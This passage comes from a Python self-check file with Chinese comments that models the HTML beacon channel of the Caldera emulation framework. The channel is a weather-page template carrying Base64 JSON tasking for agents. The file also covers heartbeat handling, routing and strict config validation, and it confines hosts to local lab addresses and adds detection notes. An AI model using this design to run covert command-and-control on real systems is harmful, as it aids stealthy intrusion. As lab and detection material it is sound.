        raise CheckError(EXIT_ARG, "E_ARG", "模板名不符合 .html 约束")
    # HTML 转义上下文值；Base64 字符集不含 HTML 特殊字符，正常路径不受影响
    rendered_value = html.escape(str(context["instructions"]), quote=True)
    return SAMPLE_WEATHER_TEMPLATE.replace("{{ instructions }}", rendered_value)

def extract_page_instructions(page_html: str) -> str:
    """从渲染后的页面提取 id=instructions 的文本，返回反转义后的字符串。"""
    # 按样例模板的固定 div id 定位 instructions 变量渲染结果
    match = INSTRUCTIONS_BLOCK_RE.search(page_html)
    if match is None:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "页面中找不到 instructions 区块")
    # 去掉 HTML 转义，得到模板变量的原始文本（正常分支为 Base64，异常分支为 "[]"）
    return html.unescape(match.group(1))

def decode_page_payload(page_html: str) -> tuple[str, Any]:
    """解析页面变量：返回 ('empty-list', []) 或 ('base64-json', dict)。

    "[]" 识别为异常分支空列表上下文；其余按正常路径 Base64 解码并 JSON 解析。
    """
    inner = extract_page_instructions(page_html)
    if inner == "[]":
        return "empty-list", []
    try:
        obj = json.loads(decode_bytes(inner))
    except (CheckError, json.JSONDecodeError) as exc:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", f"页面响应不是 Base64 JSON：{exc}") from exc
    if not isinstance(obj, dict):
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "页面响应 JSON 顶层不是对象")
    return "base64-json", obj
```

条件：见卡头前提；本段只做内存编解码与示例模板渲染，不读写文件、不联网；`SAMPLE_WEATHER_TEMPLATE` 是自写替身，非上游归档内容。
检测/噪声：无独立行为，随主流程（`_accept_beacon` 渲染与自检页面解析）触发；纯内存字符串处理，不产生网络访问、进程或主机遥测。

### 3. 请求/响应、模板装饰器与 aiohttp 路由模型

本段建立 `contact_html.py` 运行所需的 aiohttp 抽象具：`Request.text()`、`template(name)` 装饰器与 `RenderedResponse`、`Router.add_route('*', ...)`/`Application.handle` 访问日志，以及 `BaseWorldModel` 提供 `get_config`/`decode_bytes`/`encode_string`。模板名通过 `TEMPLATE_BINDING` 在运行时绑定到 `<WEATHER_TEMPLATE>` 配置值，默认 `weather.html`；`Application.handle` 无匹配路由返回 404 文本，便于对照路径错误。

```python
# html_contact_check.py 第 3/11 段：模板装饰器、请求/响应与路由应用模型
TEMPLATE_BINDING = {"name": DEFAULT_WEATHER_TEMPLATE}

class BaseWorldModel:
    """模型化 Contact 继承的 BaseWorld：提供配置读取与 Base64 文本编解码。"""

    def __init__(self, config: dict[str, Any]) -> None:
        self.config = config

    def get_config(self, key: str, default: Any = None) -> Any:
        """读取服务端配置键；未提供时返回 default。"""
        return self.config.get(key, default)

    def decode_bytes(self, text: str) -> str:
        """委托第 2 段 decode_bytes，保持 contact_html.py 第 22 行的调用写法。"""
        return decode_bytes(text)

    def encode_string(self, text: str) -> str:
        """委托第 2 段 encode_string，保持 contact_html.py 第 30 行的调用写法。"""
        return encode_string(text)

@dataclass
class Request:
    """最小 aiohttp Request 模型：只保留 text()、method、path 与 UA 头。"""

    method: str
    path: str
    body_text: str = ""
    headers: dict[str, str] = field(default_factory=dict)

    async def text(self) -> str:
        """模拟 await request.text()，返回已解码的请求体文本并做上限检查。"""
        if len(self.body_text.encode("utf-8")) > MAX_REQUEST_TEXT_BYTES:
            raise CheckError(EXIT_VERIFY, "E_VERIFY", "请求体超过自检上限")
        return self.body_text

    @property
    def user_agent(self) -> str:
        """不区分大小写取 User-Agent，缺省为空串，仅用于访问日志摘要。"""
        # 逐个请求头比较小写名称，命中后返回原值（不修改 headers）
        for key, value in self.headers.items():
            if key.lower() == "user-agent":
                return value
        return ""

@dataclass
class RenderedResponse:
    """aiohttp_jinja2 装饰器渲染后的响应：状态、Content-Type、HTML 正文与上下文。"""

    status: int
    content_type: str
    body: str
    context: dict[str, Any]

def template(name: str):
    """模型化 aiohttp_jinja2.template：把返回 context 的 handler 包装成页面响应。

    上游装饰器名固定为 weather.html；模型用 TEMPLATE_BINDING 绑定配置的
    模板名。包装器接收 *args（方法绑定时为 self, request），取末位 request
    渲染模板；渲染失败抛 CheckError(E_VERIFY)，便于区分模板缺失与 handler 异常。
    """
    def decorator(handler: Callable[..., Awaitable[dict[str, Any]]]):
        # 用 functools.wraps 保留原 handler 名称，并用 *args 兼容类方法绑定
        @functools.wraps(handler)
        async def wrapped(*args: Any) -> RenderedResponse:
            # 方法绑定调用传入 (self, request)；取末位参数确认请求对象
            request = args[-1] if args else None
            if not isinstance(request, Request):
                raise CheckError(EXIT_VERIFY, "E_VERIFY", "模板包装器缺少请求对象")
            # 先运行 handler 得到模板上下文；handler 内部已捕获 Exception 并回空指令
            context = await handler(*args)
            template_name = TEMPLATE_BINDING.get("name", name)
            body = render_weather_template(template_name, context)
            return RenderedResponse(
                status=200,
                content_type="text/html; charset=utf-8",
                body=body,
                context=context,
            )
        return wrapped
    return decorator

@dataclass
class AccessRecord:
    """Web 访问日志一条：方法、路径、状态、Content-Type、UA 与字节数。"""

    method: str
    path: str
    status: int
    content_type: str
    user_agent: str
    request_bytes: int
    response_bytes: int

class Router:
    """最小 aiohttp router：保存 (method, path, handler)，支持 '*' 通配方法。"""

    def __init__(self) -> None:
        self.routes: list[tuple[str, str, Callable[..., Awaitable[RenderedResponse]]]] = []

    def add_route(self, method: str, path: str, handler: Any) -> None:
        """注册路由；复现 Contact.start 传入 '*' 与 app.contact.html 路径的调用。"""
        # 只接受 '*' 通配或大写方法名，避免拼错的方法被静默注册
        if method != "*" and not method.isupper():
            raise CheckError(EXIT_ARG, "E_ARG", "HTTP method 非法")
        # 路径须以 / 开头、字符集受限且无连续 //；非法配置在启动阶段拒绝
        if not isinstance(path, str) or not CONTACT_PATH_RE.fullmatch(path) or "//" in path:
            raise CheckError(EXIT_ARG, "E_ARG", "app.contact.html 路径非法")
        self.routes.append((method, path, handler))
        emit_log("DEBUG", "route.registered", EXIT_OK,
                 f"route registered: method={method} path={path}")

    def match(self, method: str, path: str) -> Any | None:
        """按 method 与 path 精确匹配路由；'*' 匹配任意方法。"""
        for route_method, route_path, handler in self.routes:
            # 路径精确相等且方法为通配符或与请求方法一致才算命中
            if route_path == path and (route_method == "*" or route_method == method):
                return handler
        return None

class Application:
    """最小 aiohttp Application：持有 router 与访问日志，模拟请求分发。"""

    def __init__(self) -> None:
        self.router = Router()
        self.access_log: list[AccessRecord] = []

    async def handle(self, request: Request) -> RenderedResponse:
        """分发请求并记录访问日志；无匹配路由返回 404 文本响应。"""
        handler = self.router.match(request.method, request.path)
        if handler is None:
            # 无匹配路径时模拟 aiohttp 默认 404，不进入模板装饰器
            response = RenderedResponse(404, "text/plain; charset=utf-8", "404: Not Found", {})
        else:
            response = await handler(request)
        # 无论 200 还是 404 都记录访问日志，供检测观测摘要统计
        self.access_log.append(AccessRecord(
            method=request.method,
            path=request.path,
            status=response.status,
            content_type=response.content_type,
            user_agent=request.user_agent,
            request_bytes=len(request.body_text.encode("utf-8")),
            response_bytes=len(response.body.encode("utf-8")),
        ))
        return response

class AppService:
    """模型化 app_svc：向 Contact 暴露 application 与读配置方法。"""

    def __init__(self, config: dict[str, Any]) -> None:
        self.config = config
        self.application = Application()

    def get_config(self, key: str, default: Any = None) -> Any:
        """按 Contact.start 的 self.get_config('app.contact.html') 读取路由路径。"""
        return self.config.get(key, default)
```

条件：见卡头前提；本段只构造内存对象，`Application.handle` 不建立监听端口；请求模型只使用测试字符串与 UA，不含真实主机信息。
检测/噪声：`template` 渲染与路由匹配无系统副作用；`Application.access_log` 是内存列表，用于自检统计，不是真实 Web 访问日志。

### 4. Agent、Instruction 与 ContactSvc 心跳模型

本段模型化 `contact_svc.handle_heartbeat` 与 `c_agent.Agent` 的本卡所需部分：`Instruction.display` 对应 `contact_svc.py` 第 190–198 行的构造实参；`Agent.calculate_sleep` 按 `c_agent.py` 第 175–176 行在 `sleep_min`/`sleep_max` 间取随机整数；`ContactSvc.handle_heartbeat` 复现新/旧 agent 分支、`_sanitize_paw`、results 循环及 `instructions` 返回空列表的规则。模型不访问数据库、事件服务与文件服务，只更新内存 `agents`/`results`。

```python
# html_contact_check.py 第 4/11 段：Agent、Instruction 与 ContactSvc 心跳模型
@dataclass
class Instruction:
    """对应 contact_svc._convert_link_to_instruction 构造的 Instruction 显示字段。"""

    id: str
    sleep: int
    command: str
    executor: str
    timeout: int = 60
    payloads: list[Any] = field(default_factory=list)
    uploads: list[Any] = field(default_factory=list)
    deadman: bool = False
    delete_payload: bool = True

    @property
    def display(self) -> dict[str, Any]:
        """返回供 json.dumps 的显示 dict；字段对齐 contact_svc.py 第 190–198 行。"""
        return {
            "id": self.id,
            "sleep": self.sleep,
            "command": self.command,
            "executor": self.executor,
            "timeout": self.timeout,
            "payloads": self.payloads,
            "uploads": self.uploads,
            "deadman": self.deadman,
            "delete_payload": self.delete_payload,
        }

@dataclass
class Agent:
    """对应 c_agent.Agent 的本卡所需字段；默认值取自 agents.yml 第 5–8 行。"""

    paw: str
    contact: str = "html"
    platform: str = "unknown"
    executors: list[str] = field(default_factory=list)
    host: str = "unknown"
    sleep_min: int = 30
    sleep_max: int = 60
    watchdog: int = 0
    pending_instructions: list[Instruction] = field(default_factory=list)
    rng: random.Random = field(default_factory=lambda: random.Random(0))

    async def calculate_sleep(self) -> int:
        """复现 c_agent.py 第 175–176 行 jitter('sleep_min/sleep_max') 的整数秒取值。"""
        # 区间下界/上界，若配置反序则交换，避免 randint 抛 ValueError
        low, high = (self.sleep_max, self.sleep_min) if self.sleep_min > self.sleep_max \
            else (self.sleep_min, self.sleep_max)
        # 返回闭区间内的整数秒；上游由 BaseWorld.jitter('min/max') 实现
        return self.rng.randint(low, high)

    def heartbeat_modification(self, **kwargs: Any) -> None:
        """已有 agent 心跳更新动态字段；不覆盖 sleep_min/sleep_max/watchdog。"""
        if isinstance(kwargs.get("contact"), str):
            self.contact = kwargs["contact"]
        if isinstance(kwargs.get("platform"), str):
            self.platform = kwargs["platform"]
        if "executors" in kwargs:
            value = kwargs["executors"]
            # profile 通常给列表；字符串按逗号拆开，其他类型折为空列表
            if isinstance(value, list):
                self.executors = [str(v) for v in value if isinstance(v, (str, int, float))]
            elif isinstance(value, str):
                self.executors = [part for part in value.split(",") if part]
            else:
                self.executors = []
        if isinstance(kwargs.get("host"), str):
            self.host = kwargs["host"]

def sanitize_paw(paw: str) -> str:
    """复现 contact_svc._sanitize_paw（第 106–112 行）：只保留 \\w、'.'、'-'。"""
    return re.sub(r"[^\w.\-]", "", paw)

class ContactSvc:
    """模型化 contact_svc：维护 agents、排队指令与结果，处理 handle_heartbeat。"""

    def __init__(self, rng: random.Random | None = None) -> None:
        # 随机源供生成 paw 与 calculate_sleep 共用；默认固定种子便于自检复现
        self.rng = rng or random.Random(0)
        self.agents: dict[str, Agent] = {}
        self.results: list[dict[str, Any]] = []
        # 以下三项对应 agents.yml 第 5–8 行默认值，仅新建 agent 时生效
        self.sleep_min = 30
        self.sleep_max = 60
        self.watchdog = 0

    def queue_instruction(self, paw: str, instruction: Instruction) -> None:
        """自检辅助：给已有 paw 预置一条待领取指令（对应未领取 link）。"""
        agent = self.agents.get(paw)
        if agent is None:
            raise CheckError(EXIT_VERIFY, "E_VERIFY", "未知 paw，无法预置指令")
        agent.pending_instructions.append(instruction)

    def _generate_name(self, size: int = 6) -> str:
        """复现 c_agent.py 第 121 行：无 paw 时生成 size 位小写字母标识。"""
        return "".join(self.rng.choice("abcdefghijklmnopqrstuvwxyz") for _ in range(size))

    def _new_agent(self, kwargs: dict[str, Any]) -> Agent:
        """复现 contact_svc.py 第 78–82 行新 agent 构造；重复关键字触发 TypeError。"""
        # dict(...) 与上游写法同义：profile 已含 sleep_min/sleep_max/watchdog 时抛 TypeError
        merged = dict(sleep_min=self.sleep_min, sleep_max=self.sleep_max,
                      watchdog=self.watchdog, **kwargs)
        paw = merged.get("paw")
        if not paw:
            # paw 缺失/空串由服务端生成；非字符串保留会在后续索引时出错
            paw = self._generate_name(6)
        if not isinstance(paw, str):
            raise TypeError("paw 必须是字符串或为空")
        executors = merged.get("executors", [])
        # 把 executors 规整成字符串列表；非列表按空列表处理
        executor_list = [str(v) for v in executors if isinstance(v, (str, int, float))] \
            if isinstance(executors, list) else []
        agent = Agent(
            paw=paw,
            contact=str(merged.get("contact", "html")),
            platform=str(merged.get("platform", "unknown")),
            executors=executor_list,
            host=str(merged.get("host", "unknown")),
            sleep_min=int(merged["sleep_min"]),
            sleep_max=int(merged["sleep_max"]),
            watchdog=int(merged["watchdog"]),
            rng=self.rng,
        )
        self.agents[paw] = agent
        emit_log("DEBUG", "heartbeat.new_agent", EXIT_OK,
                 f"new html agent created: paw={paw}")
        return agent

    async def handle_heartbeat(self, **kwargs: Any) -> tuple[Agent, list[Instruction]]:
        """复现 contact_svc.py 第 57–93 行核心分支，供 HTML/HTTP 接触点共用。

        已有 agent：更新字段、保存 results；带 results 返回空指令，否则取队列。
        新 agent：按 agents.yml 默认值创建并返回队列。任何异常向上抛出，由
        contact_html._accept_beacon 的 except Exception 分支转为空 instructions。
        """
        results = kwargs.pop("results", [])
        old_paw = kwargs.get("paw")
        if old_paw:
            kwargs["paw"] = sanitize_paw(old_paw)
        existing = self.agents.get(kwargs.get("paw", "")) if kwargs.get("paw") else None
        if existing is not None:
            existing.heartbeat_modification(**kwargs)
            for result in results:
                if not isinstance(result, dict):
                    raise TypeError("result 必须是对象")
                # 按 contact_svc.py 第 67–73 行顺序读取：先 id、保存，再取 pid/status
                _ = result["id"]
                self.results.append(dict(result))
                _ = result["pid"]
                _ = result["status"]
            if results:
                # 第 75–76 行：本次回传结果时不附带任何新指令
                return existing, []
            queued = list(existing.pending_instructions)
            existing.pending_instructions.clear()
            return existing, queued
        agent = self._new_agent(kwargs)
        queued = list(agent.pending_instructions)
        agent.pending_instructions.clear()
        return agent, queued
```

条件：见卡头前提；本段只操作自检内存对象，不连接 Caldera 数据库/文件服务；`Agent` 默认 sleep 区间 30–60、watchdog 0 取自库内 `agents.yml`，不是可部署配置建议。
检测/噪声：无独立系统行为，随主流程（`Contact._accept_beacon` 与自检场景）触发；`heartbeat.new_agent` 是自检日志而非 Caldera 的 `First time html beacon` DEBUG 文本行（后者由未归档日志配置决定是否落盘）。

### 5. Contact 类：`start` 与 `@template('weather.html')` 的 `_accept_beacon`

本段严格按 `contact_html.py` 第 8–32 行实现 `Contact`：`start` 从 `app.contact.html` 读路径并以 `'*'` 调用 `router.add_route`；`_accept_beacon` 在 try 中完成“读正文 → Base64 解码 → JSON 解析 → 置 `paw`/`contact` → 心跳 → 组装响应 → 双层 instructions 编码 → 整段 Base64 → 返回模板上下文”，`except Exception` 返回 `dict(instructions=[])`。模型 `__init__` 额外接收 `config` 注入，不改变上游字段赋值与调用顺序。

```python
# html_contact_check.py 第 5/11 段：Contact 接触点 start 与 _accept_beacon
class Contact(BaseWorldModel):
    """对照 contact_html.py 第 8–32 行：name='html'，注册通配路由并用模板返回页面。"""

    def __init__(self, services: dict[str, Any], config: dict[str, Any]) -> None:
        super().__init__(config)
        # 对齐 contact_html.py 第 10–14 行的字段；模型额外接收 config 注入
        self.name = "html"
        self.description = "Accept beacons through an HTML page"
        self.app_svc = services.get("app_svc")
        self.contact_svc = services.get("contact_svc")
        # 依赖缺失时无法注册路由或转交心跳，按参数错误在启动前拒绝
        if self.app_svc is None or self.contact_svc is None:
            raise CheckError(EXIT_ARG, "E_ARG", "Contact 缺少 app_svc 或 contact_svc")

    async def start(self) -> None:
        """复现第 16–17 行：从 app.contact.html 读路径，以 '*' 方法注册 handler。"""
        # 只有服务配置里的 app.contact.html 决定路径；缺省/空值按参数错
        path = self.get_config("app.contact.html")
        if not isinstance(path, str) or not path:
            # 服务未配置 app.contact.html 时 aiohttp 会收到非法路径；模型归 E_ARG
            raise CheckError(EXIT_ARG, "E_ARG", "缺少 app.contact.html 配置")
        # 第 17 行：以 '*' 注册 handler（任意方法），register 日志为模型附加
        self.app_svc.application.router.add_route("*", path, self._accept_beacon)
        emit_log("INFO", "contact.start", EXIT_OK,
                 f"html contact route registered: path={path} method=*")

    @template("weather.html")
    async def _accept_beacon(self, request: Request) -> dict[str, Any]:
        """复现第 19–32 行：解析 Base64 JSON profile → 心跳 → 模板变量 instructions。

        正常分支返回 {'instructions': Base64(JSON(response))}；
        任意异常被 except Exception 捕获，返回 {'instructions': []}，不写日志。
        """
        try:
            # 第 22 行：await request.text() 取正文 → decode_bytes 解 Base64 → json.loads
            profile = json.loads(self.decode_bytes(await request.text()))
            # 第 23–24 行：缺失/空 paw 保留 None；contact 无条件固定为 'html'
            profile["paw"] = profile.get("paw")
            profile["contact"] = "html"
            # 第 25 行：profile 全字段作为关键字参数进入心跳分发
            agent, instructions = await self.contact_svc.handle_heartbeat(**profile)
            # 第 26–29 行：响应字段与双层 JSON 编码 instructions
            response = dict(
                paw=agent.paw,
                sleep=await agent.calculate_sleep(),
                watchdog=agent.watchdog,
                instructions=encode_instructions_field(instructions),
            )
            # 第 30 行：整体 JSON 先 Base64，再作为模板变量返回给装饰器渲染
            return dict(instructions=self.encode_string(json.dumps(response)))
        except Exception:
            # 第 31–32 行：任何异常都回空列表，无日志、无错误信封；模板照常渲染
            return dict(instructions=[])
```

条件：见卡头前提；`Contact` 需由 `ContactService` 启动（模型中直接 `await contact.start()`），`TEMPLATE_BINDING["name"]` 已绑定为合法模板名；只在隔离靶场使用 `*` 路由，不暴露到不可信网络。
检测/噪声：`_accept_beacon` 正常时返回 HTML 页面（Content-Type `text/html; charset=utf-8`），页面变量为 Base64 JSON；异常时同为 200 HTML 但 `instructions` 上下文是空列表。上游 `contact_html.py` 无日志调用，此差异只能通过响应体、agent 存储状态或主机遥测观察；模型访问日志在内存，不落盘。

### 6. 命令行选项与严格 JSON 对象加载

本段实现 D02 第 3.2 节配置流程的前半：解析 `--config`、`--selftest`、`--help` 与各占位符命令行覆盖；按 `--config` > `CSKF_CONFIG` > 默认 `./cskf.json` 确定路径；读取配置字节并执行 1 MiB 上限、拒绝 BOM、UTF-8、空文件、重复键、`NaN`/`Infinity` 与顶层非对象的严格 JSON 解析。默认配置缺失返回 `None` 跳过文件层，显式指定缺失按 `E_ARG` 退出 1。

```python
# html_contact_check.py 第 6/11 段：命令行选项与严格 JSON 对象加载
@dataclass
class CliOptions:
    """命令行解析结果：配置路径、是否显式、自检开关与各字段覆盖值。"""

    config_path: str = ""
    explicit_config: bool = False
    selftest: bool = False
    help: bool = False
    values: dict[str, str] = field(default_factory=dict)

CLI_VALUE_FLAGS = {
    "--c2-host": "c2_host",
    "--html-contact-path": "html_contact_path",
    "--weather-template": "weather_template",
    "--agent-paw": "agent_paw",
    "--log-level": "log_level",
}

def parse_args(argv: list[str]) -> CliOptions:
    """扫描 argv：识别 --help/--selftest/--config 与 5 个字段覆盖选项。"""
    opts = CliOptions()
    index = 0
    while index < len(argv):
        arg = argv[index]
        if arg == "--help":
            opts.help = True
            return opts
        if arg == "--selftest":
            opts.selftest = True
            index += 1
            continue
        if arg == "--config":
            if index + 1 >= len(argv) or not argv[index + 1]:
                raise CheckError(EXIT_ARG, "E_ARG", "--config 需要非空路径")
            opts.config_path = argv[index + 1]
            opts.explicit_config = True
            index += 2
            continue
        if arg in CLI_VALUE_FLAGS:
            if index + 1 >= len(argv) or argv[index + 1] == "":
                raise CheckError(EXIT_ARG, "E_ARG", f"{arg} 需要非空值")
            opts.values[CLI_VALUE_FLAGS[arg]] = argv[index + 1]
            index += 2
            continue
        raise CheckError(EXIT_ARG, "E_ARG", f"未知参数：{arg}")
    return opts

def resolve_config_path(opts: CliOptions) -> tuple[str, bool]:
    """按 --config > CSKF_CONFIG > 默认路径确定配置路径与是否显式指定。"""
    # 命令行路径优先且视为显式指定，缺失时不能静默回退
    if opts.config_path:
        return opts.config_path, True
    # 环境变量非空同样视为显式指定；空值与未设置等价
    env_path = os.environ.get("CSKF_CONFIG", "")
    if env_path:
        return env_path, True
    # 以上均无时使用编译默认 ./cskf.json，允许文件缺失并跳过 JSON 层
    return DEFAULT_CONFIG_PATH, False

def read_config_bytes(path: str, explicit: bool) -> bytes | None:
    """读取配置字节并限制 1 MiB；默认文件缺失返回 None，显式缺失按 E_ARG。"""
    try:
        with open(path, "rb") as handle:
            data = handle.read(MAX_CONFIG_BYTES + 1)
    except FileNotFoundError as exc:
        if explicit:
            raise CheckError(EXIT_ARG, "E_ARG", "显式配置文件不存在") from exc
        return None
    except IsADirectoryError as exc:
        # 路径指向目录：显式指定按参数错误，默认路径按缺失跳过文件层
        if explicit:
            raise CheckError(EXIT_ARG, "E_ARG", "显式配置路径是目录") from exc
        return None
    except PermissionError as exc:
        raise CheckError(EXIT_PERM, "E_PERM", "配置文件读取被拒") from exc
    except OSError as exc:
        raise CheckError(EXIT_INTERNAL, "E_INTERNAL",
                         f"配置文件读取失败：{exc.__class__.__name__}") from exc
    if len(data) > MAX_CONFIG_BYTES:
        raise CheckError(EXIT_VERIFY, "E_JSON", "配置文件超过 1 MiB")
    return data

def _reject_duplicate_keys(pairs: list[tuple[str, Any]]) -> dict[str, Any]:
    """object_pairs_hook：同一对象出现重复键时抛 ValueError 归 E_JSON。"""
    result: dict[str, Any] = {}
    for key, value in pairs:
        if key in result:
            raise ValueError(f"duplicate key: {key}")
        result[key] = value
    return result

def _reject_json_constant(token: str) -> Any:
    """parse_constant：拒绝 RFC 8259 之外的 NaN/Infinity/-Infinity。"""
    raise ValueError(f"非法 JSON 常量: {token}")

def parse_json_object(raw: bytes) -> dict[str, Any]:
    """把配置字节解析为 JSON 对象；任何语法/编码/结构问题归 E_JSON(3)。"""
    if raw.startswith(b"\xef\xbb\xbf"):
        raise CheckError(EXIT_VERIFY, "E_JSON", "配置文件含 UTF-8 BOM")
    try:
        text = raw.decode("utf-8")
    except UnicodeDecodeError as exc:
        raise CheckError(EXIT_VERIFY, "E_JSON", "配置文件不是 UTF-8") from exc
    if not text.strip():
        raise CheckError(EXIT_VERIFY, "E_JSON", "配置文件为空")
    try:
        # 严格模式：拒绝重复键与 NaN/Infinity，保留 JSON 语法错误
        obj = json.loads(text, object_pairs_hook=_reject_duplicate_keys,
                         parse_constant=_reject_json_constant)
    except (json.JSONDecodeError, ValueError) as exc:
        raise CheckError(EXIT_VERIFY, "E_JSON", f"JSON 非法：{exc}") from exc
    if not isinstance(obj, dict):
        raise CheckError(EXIT_VERIFY, "E_JSON", "JSON 顶层不是对象")
    return obj
```

条件：见卡头前提；配置示例与测试路径仅使用临时目录或回环默认值；`open` 只读配置，不修改文件；显式路径不存在或指向目录按错误返回，未知字段留到第 7 段记 WARN。
检测/噪声：读取配置会访问文件系统（若在主机审计/EDR 上观察，可能产生文件读取记录），不产生网络连接；`parse_json_object` 纯内存处理，错误消息只写 JSON 异常类信息与键名，不打印配置正文；不写日志文件。

### 7. 四层配置合并、字段校验与运行配置

本段完成 D02 第 2、3、6 节的配置注入：`env_lookup` 读取 `CSKF_<NAME>`（空值视为未设置），`merge_field` 按命令行 > 环境变量 > JSON 字段 > 默认值合并并拒绝非字符串 JSON 字段；`validate_config_values` 校验 `<C2_HOST>` 只允许回环/私网 IP 或 `.test`/`localhost`、`<HTML_CONTACT_PATH>` 以 `/` 开头且无 `//`、`<WEATHER_TEMPLATE>` 为无 `..` 的 `.html` 相对名、`<AGENT_PAW>` 字符集与 `<LOG_LEVEL>` 枚举；`load_runtime_config` 设置日志阈值、对未知字段与默认配置缺失记 WARN、输出 `config.loaded` 摘要并返回 `Config`。

```python
# html_contact_check.py 第 7/11 段：四层配置合并、字段校验与运行配置
@dataclass
class Config:
    """校验后的运行配置：6 个字段与配置路径/是否加载 JSON 的取值。"""

    c2_host: str
    html_contact_path: str
    weather_template: str
    agent_paw: str
    log_level: str
    config_path: str = DEFAULT_CONFIG_PATH
    config_loaded: bool = False

def env_lookup(field_name: str, environ: dict[str, str] | None = None) -> str | None:
    """读取 CSKF_<字段名大写> 环境变量；空值视为未设置（D02 缺省不覆盖）。"""
    env = os.environ if environ is None else environ
    # 环境变量名由字段名机械转换为大写并加 CSKF_ 前缀
    value = env.get("CSKF_" + field_name.upper())
    # 空串与缺失都返回 None，让后续层（JSON/默认值）继续生效
    return value if value not in (None, "") else None

def merge_field(field_name: str, cli_values: dict[str, str],
                json_obj: dict[str, Any], default: str,
                environ: dict[str, str] | None = None) -> str:
    """按 D02 合并顺序取字段：命令行 > CSKF_* > JSON 字段 > 默认值。"""
    # 命令行值优先级最高，解析阶段已保证为非空字符串
    if field_name in cli_values:
        return cli_values[field_name]
    # 其次是非空环境变量；再次是 JSON 字段（必须为字符串）
    env_value = env_lookup(field_name, environ)
    if env_value is not None:
        return env_value
    if field_name in json_obj:
        json_value = json_obj[field_name]
        # JSON 字段必须是字符串；数值/布尔/null/对象/数组按类型不符归 E_VERIFY
        if not isinstance(json_value, str):
            raise CheckError(EXIT_VERIFY, "E_VERIFY",
                             f"配置字段 {field_name} 必须是字符串")
        return json_value
    # 四层都没有提供时使用隔离靶场默认值
    return default

def _is_local_host(host: str) -> bool:
    """检查主机为回环/私网/链路本地 IP，或 localhost 与 .test 本地域名。"""
    if not host or host.startswith(".") or host.endswith(".") or ".." in host:
        return False
    try:
        # IP 字面量直接按 ipaddress 判定，不接受公网地址
        ip = ipaddress.ip_address(host)
        return bool(ip.is_loopback or ip.is_private or ip.is_link_local)
    except ValueError:
        pass
    if not HOST_RE.fullmatch(host):
        return False
    lowered = host.lower()
    return lowered == "localhost" or lowered.endswith(".test")

def validate_config_values(values: dict[str, str]) -> None:
    """按 D02 校验主机、路径、模板名、paw 与日志级别；失败归 E_ARG(1)。"""
    # 主机只允许回环/私网/链路本地 IP 或 localhost/.test 本地域名
    if not _is_local_host(values["c2_host"]):
        raise CheckError(EXIT_ARG, "E_ARG", "c2_host 必须是回环/私网 IP 或 .test 本地域名")
    # 路由路径必须以 / 开头，字符集符合 CONTACT_PATH_RE 且不含连续 //
    path = values["html_contact_path"]
    if not CONTACT_PATH_RE.fullmatch(path) or "//" in path:
        raise CheckError(EXIT_ARG, "E_ARG", "html_contact_path 必须以 / 开头且不含 // 或非法字符")
    # 模板名是 .html 相对名：不允许绝对路径、// 与 .. 段
    template = values["weather_template"]
    if (template.startswith("/") or "//" in template or ".." in template.split("/")
            or not TEMPLATE_RE.fullmatch(template)):
        raise CheckError(EXIT_ARG, "E_ARG", "weather_template 必须是无 .. 的 .html 相对名")
    # paw 与 _sanitize_paw 保留字符集一致；日志级别须在 D02 枚举内
    if not PAW_RE.fullmatch(values["agent_paw"]):
        raise CheckError(EXIT_ARG, "E_ARG", "agent_paw 需为 1–64 位 [A-Za-z0-9_.-]")
    if values["log_level"] not in LOG_LEVELS:
        raise CheckError(EXIT_ARG, "E_ARG", "log_level 必须是 DEBUG/INFO/WARN/ERROR")

def load_runtime_config(opts: CliOptions) -> Config:
    """按 D02 加载配置：默认缺失跳过 JSON 层，显式缺失抛 E_ARG，最后输出摘要。"""
    path, explicit = resolve_config_path(opts)
    raw = read_config_bytes(path, explicit)
    config_loaded = raw is not None
    json_obj: dict[str, Any] = parse_json_object(raw) if raw is not None else {}
    merged = {
        "c2_host": merge_field("c2_host", opts.values, json_obj, DEFAULT_C2_HOST),
        "html_contact_path": merge_field("html_contact_path", opts.values, json_obj,
                                         DEFAULT_HTML_CONTACT_PATH),
        "weather_template": merge_field("weather_template", opts.values, json_obj,
                                        DEFAULT_WEATHER_TEMPLATE),
        "agent_paw": merge_field("agent_paw", opts.values, json_obj, DEFAULT_AGENT_PAW),
        "log_level": merge_field("log_level", opts.values, json_obj, DEFAULT_LOG_LEVEL),
    }
    validate_config_values(merged)
    # 校验通过后设置日志阈值；之后 config.unknown_field/config.loaded 按级别过滤
    _LOG_STATE["threshold"] = LOG_LEVELS[merged["log_level"]]
    _LOG_STATE["level_name"] = merged["log_level"]
    for key in sorted(json_obj):
        if key not in KNOWN_CONFIG_FIELDS:
            # 未知字段只记字段名，不打印值，避免把误放的敏感信息写进日志
            emit_log("WARN", "config.unknown_field", EXIT_OK,
                     f"unknown config field ignored: {key}")
    if not config_loaded:
        emit_log("WARN", "config.default_missing", EXIT_OK,
                 "default config missing; defaults used")
    emit_log("INFO", "config.loaded", EXIT_OK,
             f"config loaded: host={merged['c2_host']} path={merged['html_contact_path']} "
             f"template={merged['weather_template']} paw={merged['agent_paw']} "
             f"log_level={merged['log_level']} json_loaded={str(config_loaded).lower()}")
    return Config(
        c2_host=merged["c2_host"],
        html_contact_path=merged["html_contact_path"],
        weather_template=merged["weather_template"],
        agent_paw=merged["agent_paw"],
        log_level=merged["log_level"],
        config_path=path,
        config_loaded=config_loaded,
    )
```

条件：见卡头前提；配置路径仅为回环/临时目录示例，`--c2-host` 等命令行值只写在测试命令中；合并过程只读环境与内存 JSON，不修改全局环境变量、不写配置文件。
检测/噪声：配置加载会读取文件并写 `stderr` JSON Lines（`config.loaded`、可选 WARN）；`config.unknown_field` 只含字段名，不输出值；纯本地操作，无网络流量与监听端口，运行记录不提交入库。

### 8. 自检辅助与正常链路场景

本段构造离线自检的场景辅助（`require`、`make_profile`、`make_request`、`new_lab`、`send_profile`、`assert_ok_page`、`assert_empty_page`）并执行正常链路：校验 `start()` 以 `('*', <HTML_CONTACT_PATH>, _accept_beacon)` 注册路由；携带 `<AGENT_PAW>` 首跳得到 `paw/sleep/watchdog/instructions="[]"` 的 Base64 JSON 页面且 `contact='html'`；预置一条指令后第二次心跳通过两层 JSON 解码取回 `i.display`；带 `results` 的心跳保存结果且 `instructions="[]"`；无 `paw` 的新 agent 由服务端生成 6 位小写字母。所有请求只在内存 `Application` 中分发，UA 为测试字符串 `CSKF-Lab-Browser/1.0`。

```python
